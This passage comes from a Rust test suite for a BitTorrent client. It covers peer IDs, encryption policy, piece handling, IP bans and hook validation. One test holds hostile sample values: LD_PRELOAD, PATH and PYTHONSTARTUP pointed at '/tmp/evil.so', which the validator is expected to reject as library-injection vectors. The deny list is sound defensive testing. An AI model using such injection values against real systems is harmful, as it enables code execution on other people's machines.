            save_path: "/downloads/isos".to_owned(),
        },
        magnet,
        SwarmInitConfig {
            initial_paused: true,
            lsd_enabled: true,
            ..SwarmInitConfig::default()
        },
        &IpBlocklist::new(),
        1_000,
    );
    assert!(paused_magnet_swarm.paused);
    assert!(
        !paused_effects.iter().any(|e| !matches!(
            e,
            bt_core::SwarmEffect::EmitEvent(bt_core::SwarmEvent::TorrentAdded { .. })
        )),
        "paused magnet must emit only TorrentAdded, got: {paused_effects:?}"
    );
}

fn build_test_v1_metainfo_with_trackers(
    name: &str,
    is_private: bool,
    trackers: &[&str],
) -> bt_metainfo::TorrentMetainfo {
    let mut info = BTreeMap::new();
    info.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(16_384));
    info.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(name.as_bytes().to_vec()),
    );
    info.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(16_384),
    );
    info.insert(
        b"pieces".to_vec(),
        bt_bencode::BencodeValue::Bytes(vec![0x55_u8; 20]),
    );
    if is_private {
        info.insert(b"private".to_vec(), bt_bencode::BencodeValue::Int(1));
    }
    let mut root = BTreeMap::new();
    if let Some(first) = trackers.first() {
        root.insert(
            b"announce".to_vec(),
            bt_bencode::BencodeValue::Bytes(first.as_bytes().to_vec()),
        );
    }
    if trackers.len() > 1 {
        let tiers = trackers
            .iter()
            .map(|u| {
                bt_bencode::BencodeValue::List(vec![bt_bencode::BencodeValue::Bytes(
                    u.as_bytes().to_vec(),
                )])
            })
            .collect();
        root.insert(
            b"announce-list".to_vec(),
            bt_bencode::BencodeValue::List(tiers),
        );
    }
    root.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info));
    let raw = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict(root));
    bt_metainfo::parse_torrent(&raw).unwrap_or_else(|e| panic!("parse_torrent failed: {e}"))
}

#[tokio::test]
async fn scoped_peer_ids_independent_dht_id_bep10_version_and_passkey_warning() {
    let clock = Arc::new(bt_sim::SimClock::new());
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("empty tls failed: {e}"));
    let harness = SimNetHarness::with_clock((*clock).clone(), 0x1130_0001);
    let cli_ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10));
    harness.add_interface("eth0", vec![cli_ip]);
    let transport: Arc<dyn NetTransport> = Arc::new(harness.transport(
        CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        "eth0",
        tls.clone(),
    ));
    let disk: Arc<dyn bt_core::SwarmDisk> = Arc::new(bt_disk::BtDiskEngine::with_backend(
        bt_disk::DiskConfig::default(),
        Arc::new(bt_disk::SimStorageBackend::new(bt_sim::SimDisk::new(
            bt_sim::SimDiskConfig::default(),
            1,
        ))),
        Arc::clone(&clock) as Arc<dyn bt_sim::Clock>,
    ));
    let state: Arc<dyn bt_core::StateStore> = Arc::new(bt_state::EphemeralStateStore::new_locked());

    let mut opts = bt_core::SessionOptions::new(
        bt_core::SessionConfig {
            stealth_mode: true,
            ..bt_core::SessionConfig::default()
        },
        tls,
    );
    opts.enable_tcp_listener = false;
    opts.enable_utp = false;
    opts.enable_dht = true;
    opts.enable_dht_socket = false;

    let handle = bt_core::SessionSupervisor::start(
        opts,
        Arc::clone(&clock) as Arc<dyn bt_sim::Clock>,
        transport,
        disk,
        state,
    )
    .await
    .unwrap_or_else(|e| panic!("supervisor start failed: {e}"));

    let passkey_url = "https://priv.example/announce?passkey=0123456789abcdef0123456789abcdef";
    let priv1 = build_test_v1_metainfo_with_trackers("priv1", true, &[passkey_url]);
    let priv2 = build_test_v1_metainfo_with_trackers("priv2", true, &[passkey_url]);
    let pub_pass = build_test_v1_metainfo_with_trackers("pub_pass", false, &[passkey_url]);

    assert!(
        handle
            .add_torrent(TorrentId(1), "/dl/1", priv1, Vec::new(), None)
            .await
            .is_ok()
    );
    assert!(
        handle
            .add_torrent(TorrentId(2), "/dl/2", priv2, Vec::new(), None)
            .await
            .is_ok()
    );
    assert!(
        handle
            .add_torrent(TorrentId(3), "/dl/3", pub_pass, Vec::new(), None)
            .await
            .is_ok()
    );

    let s1 = handle
        .torrent_status(TorrentId(1))
        .await
        .unwrap_or_else(|| panic!("status 1 missing"));
    let s2 = handle
        .torrent_status(TorrentId(2))
        .await
        .unwrap_or_else(|| panic!("status 2 missing"));
    let s3 = handle
        .torrent_status(TorrentId(3))
        .await
        .unwrap_or_else(|| panic!("status 3 missing"));

    // Every torrent gets a fresh, distinct CSPRNG peer_id.
    assert_ne!(s1.local_peer_id, s2.local_peer_id);
    assert_ne!(s1.local_peer_id, s3.local_peer_id);
    assert_ne!(s2.local_peer_id, s3.local_peer_id);

    // Private torrents hard-disable stealth prefix randomization and keep `-DK0400-`.
    assert_eq!(s1.local_peer_id.0.get(..8), Some(b"-DK0400-".as_slice()));
    assert_eq!(s2.local_peer_id.0.get(..8), Some(b"-DK0400-".as_slice()));
    // Public torrent in stealth mode randomizes all 20 bytes.
    assert_ne!(s3.local_peer_id.0.get(..8), Some(b"-DK0400-".as_slice()));

    // DHT node ID is generated independently of peer_id.
    let dht_id = handle
        .dht_node_id()
        .unwrap_or_else(|| panic!("DHT node id must be present"));
    assert_ne!(dht_id.0, handle.local_peer_id().0);
    assert_ne!(dht_id.0, s1.local_peer_id.0);
    assert_ne!(dht_id.0, s3.local_peer_id.0);

    // Passkey warning fires on private=0 passkeyed torrent and stays silent on private=1.
    assert!(s1.warnings.is_empty());
    assert!(s2.warnings.is_empty());
    assert!(
        s3.warnings
            .iter()
            .any(|w| w.contains("private=0") && w.contains("passkey")),
        "expected private=0 passkey warning, got: {:?}",
        s3.warnings
    );

    handle.shutdown().await;

    // Verify wire PeerHandshake + tracker announce peer_id agreement and BEP 10 `v`.
    let priv_meta = build_test_v1_metainfo_with_trackers("priv_wire", true, &[passkey_url]);
    let priv_pid = PeerId(*b"-DK0400-AABBCCDDEEFF");
    let mut cfg = SwarmInitConfig::default();
    cfg.session.stealth_mode = true;
    cfg.listen_endpoints = vec![bt_tracker::ListenEndpoint::local(
        1,
        SocketAddr::new(cli_ip, 51_413),
    )];
    let (mut priv_swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(10),
            generation: 1,
            local_peer_id: priv_pid,
            save_path: "/dl/10".to_owned(),
        },
        priv_meta,
        None,
        Vec::new(),
        cfg,
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("from_metainfo failed: {e}"));

    assert_eq!(priv_swarm.local_handshake().peer_id, priv_pid);
    let trk_client = bt_tracker::CompartmentTrackerClient::new(
        Arc::new(
            harness.transport(
                CompartmentPolicy::Clearnet {
                    dns_policy: DnsPolicy::InterfaceDnsOnly,
                },
                "eth0",
                StrictTlsConfig::with_custom_roots(std::iter::empty())
                    .unwrap_or_else(|e| panic!("tls: {e}")),
            ),
        ),
        StrictTlsConfig::with_custom_roots(std::iter::empty())
            .unwrap_or_else(|e| panic!("tls: {e}")),
        bt_net::PrivacyPolicy::default(),
        Arc::clone(&clock) as Arc<dyn bt_sim::Clock>,
    );
    let jobs = priv_swarm
        .tracker_state
        .as_mut()
        .unwrap_or_else(|| panic!("tracker_state"))
        .collect_due_announces(
            1_000,
            &CompartmentPolicy::Clearnet {
                dns_policy: DnsPolicy::InterfaceDnsOnly,
            },
            &trk_client,
            Some(&trk_client),
        );
    assert_eq!(jobs.first().map(|j| j.req.peer_id), Some(priv_pid));

    // BEP 10 `v` = "Diskrete 0.4.0" on private even in stealth mode, omitted on public stealth.
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)), 51_413);
    let pk = priv_swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert peer"));
    let (tx, _rx) = tokio::sync::mpsc::channel(4);
    let _ = priv_swarm.on_peer_connected(pk, addr, PeerTransportKind::Tcp, true, tx, 1_100);
    let effs = priv_swarm.on_peer_events(
        pk,
        vec![PeerWireEvent::HandshakeCompleted(PeerHandshake::new(
            priv_swarm.info_hashes.primary_v1_or_truncated(),
            PeerId(*b"-UT3500-112233445566"),
        ))],
        &CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        &IpBlocklist::new(),
        1_100,
    );
    let priv_v = effs.iter().find_map(|e| match e {
        SwarmEffect::SendPeerCmd(_, PeerTxCmd::SendExtendedHandshake { client_version, .. }) => {
            Some(client_version.clone())
        }
        _ => None,
    });
    assert_eq!(priv_v, Some(Some("Diskrete 0.4.0".to_owned())));

    let mut pub_swarm = magnet_swarm(MsePolicy::Required);
    let pk_pub = pub_swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert pub peer"));
    let (tx2, _rx2) = tokio::sync::mpsc::channel(4);
    let _ = pub_swarm.on_peer_connected(pk_pub, addr, PeerTransportKind::Tcp, true, tx2, 1_100);
    let effs_pub = pub_swarm.on_peer_events(
        pk_pub,
        vec![PeerWireEvent::HandshakeCompleted(PeerHandshake::new(
            pub_swarm.info_hashes.primary_v1_or_truncated(),
            PeerId(*b"-UT3500-112233445566"),
        ))],
        &CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        &IpBlocklist::new(),
        1_100,
    );
    let pub_v = effs_pub.iter().find_map(|e| match e {
        SwarmEffect::SendPeerCmd(_, PeerTxCmd::SendExtendedHandshake { client_version, .. }) => {
            Some(client_version.clone())
        }
        _ => None,
    });
    assert_eq!(pub_v, Some(Some("Diskrete 0.4.0".to_owned())));

    let mut stealth_pub_cfg = SwarmInitConfig::default();
    stealth_pub_cfg.session.stealth_mode = true;
    let magnet_pub = bt_metainfo::parse_magnet_uri(
        "magnet:?xt=urn:btih:6666666666666666666666666666666666666666",
    )
    .unwrap_or_else(|e| panic!("magnet parse failed: {e}"));
    let (mut stealth_pub_swarm, _) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(11),
            generation: 1,
            local_peer_id: PeerId([0x77_u8; 20]),
            save_path: "/dl/11".to_owned(),
        },
        magnet_pub,
        stealth_pub_cfg,
        &IpBlocklist::new(),
        1_000,
    );
    let pk_sp = stealth_pub_swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert stealth pub peer"));
    let (tx3, _rx3) = tokio::sync::mpsc::channel(4);
    let _ =
        stealth_pub_swarm.on_peer_connected(pk_sp, addr, PeerTransportKind::Tcp, true, tx3, 1_100);
    let effs_sp = stealth_pub_swarm.on_peer_events(
        pk_sp,
        vec![PeerWireEvent::HandshakeCompleted(PeerHandshake::new(
            stealth_pub_swarm.info_hashes.primary_v1_or_truncated(),
            PeerId(*b"-UT3500-112233445566"),
        ))],
        &CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        &IpBlocklist::new(),
        1_100,
    );
    let sp_v = effs_sp.iter().find_map(|e| match e {
        SwarmEffect::SendPeerCmd(_, PeerTxCmd::SendExtendedHandshake { client_version, .. }) => {
            Some(client_version.clone())
        }
        _ => None,
    });
    assert_eq!(sp_v, Some(None));
}

#[test]
fn mse_advertised_peer_never_downgrades_and_compartment_matrix_holds() {
    assert_eq!(
        bt_core::default_mse_policy_for_compartment(&CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        }),
        MsePolicy::Preferred
    );
    assert_eq!(
        bt_core::default_mse_policy_for_compartment(&CompartmentPolicy::VpnInterface {
            if_name: "wg0".to_owned(),
            address_family: AddressFamilyPolicy::AutoFromInterface,
            strict_kill_switch: true,
            suppress_v6_if_v4_only: true,
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        }),
        MsePolicy::Preferred
    );
    assert_eq!(
        bt_core::default_mse_policy_for_compartment(&CompartmentPolicy::Proxy {
            kind: bt_net::ProxyKind::Socks5,
            host: "127.0.0.1".to_owned(),
            port: 1080,
            auth: None,
            proxy_hostnames: true,
            udp_mode: bt_net::ProxyUdpMode::Socks5UdpAssociate,
            bind_interface: None,
        }),
        MsePolicy::Preferred
    );
    assert_eq!(
        bt_core::default_mse_policy_for_compartment(&CompartmentPolicy::I2pSam {
            sam_endpoint: SocketAddr::new(IpAddr::V4(Ipv4Addr::LOCALHOST), 7656),
        }),
        MsePolicy::Disabled
    );

    // Peer that advertised MSE capability (BEP 10 `e=1` or PEX `ENCRYPTION`) must NEVER downgrade
    // to plaintext after a pre-handshake RST even under MsePolicy::Preferred.
    let mut swarm = magnet_swarm(MsePolicy::Preferred);
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 36)), 51_415);
    let key = swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Pex, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert peer"));
    swarm.record_peer_mse_advertised(key);

    let (tx, _rx) = tokio::sync::mpsc::channel(4);
    let _ = swarm.on_peer_connected(key, addr, PeerTransportKind::Tcp, true, tx, 2_000);
    swarm.on_peer_disconnected(key, true);
    assert!(
        !swarm.peer_table.get(key).is_some_and(|e| e.mse_failed),
        "MSE-advertised peer must never arm plaintext fallback"
    );
    assert_eq!(
        swarm.peer_driver_config_for(key).mse_policy,
        MsePolicy::Preferred
    );
}

#[test]
fn pr211_rate_limiter_and_automation_scheduler_integration() {
    use bt_core::{AltSpeedScheduler, AutomationManager, BandwidthLimits, SessionRateLimiter};

    let clock = Arc::new(bt_sim::SimClock::new());
    clock.advance_ms(10_000);
    let limiter = SessionRateLimiter::new(clock.clone());
    let auto = AutomationManager::default();
    let mut sched = AltSpeedScheduler::new(
        true,
        BandwidthLimits {
            download_kib_s: 128,
            upload_kib_s: 64,
        },
        BandwidthLimits {
            download_kib_s: 32,
            upload_kib_s: 16,
        },
    );
    let _ = sched.set_minute_index(5, true);
    auto.set_scheduler(sched);
    auto.attach_rate_limiter(Arc::clone(&limiter), 5);
    assert_eq!(limiter.global_limits_bps(), (32 * 1024, 16 * 1024));

    let (_active, _) = auto.toggle_alt_speed(5);
    assert_eq!(limiter.global_limits_bps(), (128 * 1024, 64 * 1024));
}

#[test]
fn pr211_direct_to_slab_piece_and_unsolicited_piece_rejected() {
    use bt_core::{BlockPayload, PeerDriverConfig, PeerWireDriver};
    use bt_disk::PooledBlock;
    use bt_wire::{PeerWireCodec as _, StandardWireCodec, WireError};

    let ih = bt_core::InfoHashV1([0x12_u8; 20]);
    let local_hs = PeerHandshake::new(ih, PeerId([1_u8; 20]));
    let remote_hs = PeerHandshake::new(ih, PeerId([2_u8; 20]));
    let cfg = PeerDriverConfig {
        mse_policy: MsePolicy::Disabled,
        metadata_known: true,
        num_pieces: 4,
        piece_length: 16_384,
        total_length: 4 * 16_384,
        ..PeerDriverConfig::default()
    };
    let mut driver = PeerWireDriver::new_outbound(
        IpAddr::V4(Ipv4Addr::new(93, 184, 216, 40)),
        local_hs,
        cfg,
        1_000,
    )
    .unwrap_or_else(|e| panic!("driver failed: {e}"));
    let _ = driver
        .on_bytes(&remote_hs.to_bytes(), 1_010)
        .unwrap_or_else(|e| panic!("hs failed: {e}"));

    let mut codec = StandardWireCodec::default();
    let mut unchoke = Vec::new();
    codec
        .encode(&PeerMessage::Unchoke, &mut unchoke)
        .unwrap_or_else(|e| panic!("encode unchoke: {e}"));
    let _ = driver
        .on_bytes(&unchoke, 1_020)
        .unwrap_or_else(|e| panic!("unchoke failed: {e}"));

    // Solicited Piece decodes directly into pre-allocated PooledBlock slab.
    driver
        .queue_request(0, 0, 16_384)
        .unwrap_or_else(|e| panic!("queue request failed: {e}"));
    let payload = vec![0xA5_u8; 16_384];
    let mut piece_frame = Vec::new();
    codec
        .encode(
            &PeerMessage::Piece {
                index: 0,
                begin: 0,
                data: payload.clone(),
            },
            &mut piece_frame,
        )
        .unwrap_or_else(|e| panic!("encode piece: {e}"));
    let mut slab = Some(PooledBlock::new_zeroed());
    let (evs, blocks) = driver
        .on_bytes_in_place_with_slab(&mut piece_frame, 1_030, &mut slab)
        .unwrap_or_else(|e| panic!("slab decode failed: {e}"));
    assert!(evs.is_empty());
    assert!(slab.is_none());
    assert_eq!(blocks.len(), 1);
    assert!(matches!(
        blocks.first().map(|b| &b.payload),
        Some(BlockPayload::Slab { len: 16_384, .. })
    ));
    assert_eq!(
        blocks.first().map(|b| b.payload.as_slice()),
        Some(payload.as_slice())
    );

    // Late block after Cancel is ignored silently without breaking the connection.
    driver
        .queue_request(1, 0, 16_384)
        .unwrap_or_else(|e| panic!("queue req 1: {e}"));
    driver
        .send_cancel(1, 0, 16_384)
        .unwrap_or_else(|e| panic!("cancel req 1: {e}"));
    let mut cancel_piece_frame = Vec::new();
    codec
        .encode(
            &PeerMessage::Piece {
                index: 1,
                begin: 0,
                data: payload.clone(),
            },
            &mut cancel_piece_frame,
        )
        .unwrap_or_else(|e| panic!("encode cancel piece: {e}"));
    let mut slab2 = Some(PooledBlock::new_zeroed());
    let (evs2, blocks2) = driver
        .on_bytes_in_place_with_slab(&mut cancel_piece_frame, 1_040, &mut slab2)
        .unwrap_or_else(|e| panic!("late cancelled piece should be ignored: {e}"));
    assert!(evs2.is_empty());
    assert!(blocks2.is_empty());

    // Unsolicited Piece must be rejected with ProtocolViolation.
    let mut unsolicited_frame = Vec::new();
    codec
        .encode(
            &PeerMessage::Piece {
                index: 2,
                begin: 0,
                data: payload,
            },
            &mut unsolicited_frame,
        )
        .unwrap_or_else(|e| panic!("encode unsolicited piece: {e}"));
    let err = driver.on_bytes_in_place_with_slab(&mut unsolicited_frame, 1_050, &mut None);
    assert!(matches!(err, Err(WireError::ProtocolViolation(_))));
}

#[test]
fn c1_direct_slab_cancelled_piece_followed_by_valid_pieces_in_single_batch() {
    use bt_core::{BlockPayload, PeerDriverConfig, PeerWireDriver};
    use bt_disk::PooledBlock;
    use bt_wire::{PeerWireCodec as _, StandardWireCodec};

    let ih = bt_core::InfoHashV1([0x34_u8; 20]);
    let local_hs = PeerHandshake::new(ih, PeerId([1_u8; 20]));
    let remote_hs = PeerHandshake::new(ih, PeerId([2_u8; 20]));
    let cfg = PeerDriverConfig {
        mse_policy: MsePolicy::Disabled,
        metadata_known: true,
        num_pieces: 4,
        piece_length: 16_384,
        total_length: 4 * 16_384,
        ..PeerDriverConfig::default()
    };
    let mut driver = PeerWireDriver::new_outbound(
        IpAddr::V4(Ipv4Addr::new(93, 184, 216, 41)),
        local_hs,
        cfg,
        1_000,
    )
    .unwrap_or_else(|e| panic!("driver failed: {e}"));
    let _ = driver
        .on_bytes(&remote_hs.to_bytes(), 1_010)
        .unwrap_or_else(|e| panic!("hs failed: {e}"));

    let mut codec = StandardWireCodec::default();
    let mut unchoke = Vec::new();
    codec
        .encode(&PeerMessage::Unchoke, &mut unchoke)
        .unwrap_or_else(|e| panic!("encode unchoke: {e}"));
    let _ = driver
        .on_bytes(&unchoke, 1_020)
        .unwrap_or_else(|e| panic!("unchoke failed: {e}"));

    for idx in 0_u32..3 {
        driver
            .queue_request(idx, 0, 16_384)
            .unwrap_or_else(|e| panic!("queue request {idx} failed: {e}"));
    }
    driver
        .send_cancel(0, 0, 16_384)
        .unwrap_or_else(|e| panic!("cancel request 0 failed: {e}"));

    let payload0 = vec![0x11_u8; 16_384];
    let payload1 = vec![0x22_u8; 16_384];
    let payload2 = vec![0x33_u8; 16_384];
    let mut batch = Vec::new();
    for (index, data) in [
        (0_u32, payload0),
        (1_u32, payload1.clone()),
        (2_u32, payload2.clone()),
    ] {
        codec
            .encode(
                &PeerMessage::Piece {
                    index,
                    begin: 0,
                    data,
                },
                &mut batch,
            )
            .unwrap_or_else(|e| panic!("encode piece {index}: {e}"));
    }

    let mut slab = Some(PooledBlock::new_zeroed());
    let (evs, blocks) = driver
        .on_bytes_in_place_with_slab(&mut batch, 1_030, &mut slab)
        .unwrap_or_else(|e| panic!("batch decode failed: {e}"));
    assert!(evs.is_empty());
    assert!(
        slab.is_none(),
        "preallocated slab must be used for the first accepted piece after a cancelled piece"
    );
    assert_eq!(
        blocks.len(),
        2,
        "both valid pieces after the cancelled piece in the same TCP read batch must be delivered"
    );
    assert_eq!(blocks.first().map(|b| (b.index, b.begin)), Some((1, 0)));
    assert!(matches!(
        blocks.first().map(|b| &b.payload),
        Some(BlockPayload::Slab { len: 16_384, .. })
    ));
    assert_eq!(
        blocks.first().map(|b| b.payload.as_slice()),
        Some(payload1.as_slice())
    );
    assert_eq!(blocks.get(1).map(|b| (b.index, b.begin)), Some((2, 0)));
    assert_eq!(
        blocks.get(1).map(|b| b.payload.as_slice()),
        Some(payload2.as_slice())
    );
}

#[test]
fn pr211_inbound_mse_o1_resolver_utpex_blocklist_smartban_and_close_before_remove() {
    use bt_core::{PeerDriverConfig, PeerTable, PeerWireDriver, TorrentIndex};
    use bt_wire::{MseInitiator, PexFlags, PexPeer, UtPexMsg};

    // 1. O(1) TorrentIndex MSE req2 lookup + PeerWireDriver::new_inbound_with_resolver.
    let mut index = TorrentIndex::new();
    let ih1 = bt_core::InfoHashV1([0x31_u8; 20]);
    let ih2 = bt_core::InfoHashV1([0x32_u8; 20]);
    let _ = index.insert(TorrentId(1), bt_metainfo::InfoHashSet::V1(ih1), 16);
    let _ = index.insert(TorrentId(2), bt_metainfo::InfoHashSet::V1(ih2), 16);
    let req2 = bt_core::mse_req2_hash(&ih2);
    assert_eq!(index.lookup_mse_req2_info_hash(&req2), Some(ih2));

    let resolver: bt_wire::mse::MseReq2Resolver =
        Arc::new(move |r| index.lookup_mse_req2_info_hash(r));
    let remote_hs = PeerHandshake::new(ih2, PeerId([4_u8; 20]));
    let mut hs_bytes = Vec::new();
    remote_hs.encode(&mut hs_bytes);
    let mut init = MseInitiator::new(MsePolicy::Required, ih2, hs_bytes)
        .unwrap_or_else(|e| panic!("init failed: {e}"));
    let mut resp_driver = PeerWireDriver::new_inbound_with_resolver(
        IpAddr::V4(Ipv4Addr::new(93, 184, 216, 50)),
        PeerHandshake::new(ih1, PeerId([5_u8; 20])),
        resolver,
        None,
        PeerDriverConfig {
            mse_policy: MsePolicy::Required,
            ..PeerDriverConfig::default()
        },
        10,
    )
    .unwrap_or_else(|e| panic!("resp driver failed: {e}"));

    for step in 0..8 {
        let out_c = init.take_outbound();
        if !out_c.is_empty() {
            let _ = resp_driver.on_bytes(&out_c, 20 + step);
        }
        let out_s = resp_driver.take_outbound();
        if !out_s.is_empty() {
            let _ = init.feed_input(&out_s);
        }
        if resp_driver.is_handshake_complete() {
            break;
        }
    }
    assert!(resp_driver.is_handshake_complete());
    assert!(resp_driver.is_encrypted());

    // 2. SmartBan normalized IP survives PeerTable eviction & port changes.
    let mut pt = PeerTable::new(8);
    let bad_v4 = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 77)), 51_413);
    let bad_pk = pt
        .insert_or_get(bad_v4, PeerSource::Pex, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert bad peer"));
    pt.ban_peer(bad_pk);
    for i in 1..64_u8 {
        let cand = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 217, i)), 51_413);
        let _ = pt.insert_or_get(cand, PeerSource::Pex, &IpBlocklist::new());
    }
    let bad_v6_mapped_other_port = SocketAddr::new(
        IpAddr::V6(std::net::Ipv6Addr::new(
            0, 0, 0, 0, 0, 0xffff, 0x5db8, 0xd84d,
        )),
        61_000,
    );
    assert!(pt.is_ip_banned(bad_v6_mapped_other_port.ip()));
    assert!(
        pt.insert_or_get(
            bad_v6_mapped_other_port,
            PeerSource::Incoming,
            &IpBlocklist::new(),
        )
        .is_none(),
        "normalized IP ban must survive table eviction and port/v4-mapped rotation"
    );

    // 3. UtPex honors session IpBlocklist & disconnect sends Close before removal.
    let mut swarm = magnet_swarm(MsePolicy::Preferred);
    let mut bl = IpBlocklist::new();
    let _ = bl.add_cidr(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 0)), 24);
    let peer_addr = SocketAddr::from(([93, 184, 216, 80], 51_413));
    let pk = swarm
        .peer_table
        .insert_or_get(peer_addr, PeerSource::Tracker, &bl)
        .unwrap_or_else(|| panic!("insert peer"));
    let (tx, mut rx) = tokio::sync::mpsc::channel(8);
    let _ = swarm.on_peer_connected(pk, peer_addr, PeerTransportKind::Tcp, false, tx, 1_000);
    let blocked_pex = SocketAddr::from(([198, 51, 100, 99], 51_413));
    let allowed_pex = SocketAddr::from(([93, 184, 216, 81], 51_413));
    let _ = swarm.on_peer_events(
        pk,
        vec![PeerWireEvent::UtPex(UtPexMsg {
            added: vec![
                PexPeer {
                    addr: blocked_pex,
                    flags: PexFlags(0),
                },
                PexPeer {
                    addr: allowed_pex,
                    flags: PexFlags(0),
                },
            ],
            dropped: Vec::new(),
            added6: Vec::new(),
            dropped6: Vec::new(),
        })],
        &CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        &bl,
        1_100,
    );
    assert!(swarm.peer_table.get_by_addr(blocked_pex).is_none());
    assert!(swarm.peer_table.get_by_addr(allowed_pex).is_some());

    // Pause delivers Close to rx channel before peer removal.
    let (_eff, _stops) = swarm.pause(None);
    assert!(matches!(rx.try_recv(), Ok(PeerTxCmd::Close)));
}

#[test]
fn pr211_hook_env_and_interpreter_prefix_and_lsd_per_torrent_cooldown() {
    use bt_core::{ExternalHookConfig, ExternalHookRunner, HookEvent, LsdService};
    use std::collections::BTreeMap;

    for bad_env in [
        "LD_PRELOAD",
        "dyld_insert_libraries",
        "PATH",
        "PYTHONSTARTUP",
    ] {
        let mut env = BTreeMap::new();
        env.insert(bad_env.to_owned(), "/tmp/evil.so".to_owned());
        let cfg = ExternalHookConfig {
            event: HookEvent::TorrentCompleted,
            program: std::path::PathBuf::from("/usr/local/bin/notify"),
            args: vec![],
            allow_script_wrappers: false,
            allow_leading_dash_args: false,
            timeout_ms: 500,
            env,
        };
        assert!(
            matches!(
                ExternalHookRunner::validate_config(&cfg),
                Err(bt_core::AutomationError::InvalidHookArgument(_))
            ),
            "env var {bad_env} must be rejected"
        );
    }

    for interp in ["python3.12", "py.exe", "wsl.exe", "node20"] {
        let cfg = ExternalHookConfig {
            event: HookEvent::TorrentCompleted,
            program: std::path::PathBuf::from(interp),
            args: vec![],
            allow_script_wrappers: false,
            allow_leading_dash_args: false,
            timeout_ms: 500,
            env: BTreeMap::new(),
        };
        assert!(
            matches!(
                ExternalHookRunner::validate_config(&cfg),
                Err(bt_core::AutomationError::ScriptWrapperRefused { .. })
            ),
            "interpreter family {interp} must be refused"
        );
    }

    // LsdService tracks cooldown independently per InfoHashV1.
    let mut rng = bt_sim::SimRng::from_seed(77);
    let mut lsd = LsdService::new(true, &mut rng);
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let ih_a = bt_core::InfoHashV1([0xAA_u8; 20]);
    let ih_b = bt_core::InfoHashV1([0xBB_u8; 20]);
    assert!(
        lsd.build_announce_packet(&clearnet, false, 6881, ih_a, 10_000)
            .ok()
            .flatten()
            .is_some()
    );
    assert!(
        lsd.build_announce_packet(&clearnet, false, 6881, ih_a, 20_000)
            .ok()
            .flatten()
            .is_none(),
        "same torrent within 5m cooldown must be suppressed"
    );
    assert!(
        lsd.build_announce_packet(&clearnet, false, 6881, ih_b, 20_000)
            .ok()
            .flatten()
            .is_some(),
        "second torrent must NOT be blocked by first torrent's LSD cooldown"
    );
}

#[tokio::test]
async fn pr211_telemetry_live_rates_unsolicited_hashes_nat_timeout_and_watch_shutdown() {
    use bt_core::{
        NatMapper, PeerDriverConfig, PeerWireDriver, SessionConfig, SessionOptions,
        SessionSupervisor,
    };
    use bt_net::{NetError, NetTransport, StrictTlsConfig};

    // 1. NatMapper bounds silent gateway timeouts via reply_timeout instead of hanging.
    let sim_harness = SimNetHarness::new(0x2111);
    sim_harness.add_interface("eth0", vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 10))]);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls init failed: {e}"));
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let transport: Arc<dyn NetTransport> =
        Arc::new(sim_harness.transport(clearnet.clone(), "eth0", tls));
    let clock = Arc::new(bt_sim::SimClock::new());
    let mapper = NatMapper::new(
        Arc::clone(&transport),
        true,
        false,
        Some(IpAddr::V4(Ipv4Addr::new(192, 0, 2, 1))),
        IpAddr::V4(Ipv4Addr::new(192, 0, 2, 10)),
    )
    .with_reply_timeout(clock.clone(), 50);

    let clock_adv = Arc::clone(&clock);
    let adv_task = tokio::spawn(async move {
        for _ in 0..10 {
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
            clock_adv.advance_ms(20);
        }
    });
    let mut rng = bt_sim::SimRng::from_seed(99);
    let res = mapper.map_tcp_and_udp(6881, 60, &mut rng).await;
    adv_task.abort();
    assert!(matches!(
        res,
        Err(bt_core::CoreError::Net(NetError::PolicyRejected(_)))
    ));

    // 2. Live peer telemetry (`encrypted`, download/upload rates, snub timestamp, inactive seeding)
    //    and unsolicited BEP 52 `Hashes` ignore.
    let mut swarm = magnet_swarm(MsePolicy::Required);
    let peer_addr = SocketAddr::from(([93, 184, 216, 95], 51_413));
    let pk = swarm
        .peer_table
        .insert_or_get(peer_addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert peer"));
    let (tx, _rx) = tokio::sync::mpsc::channel(8);
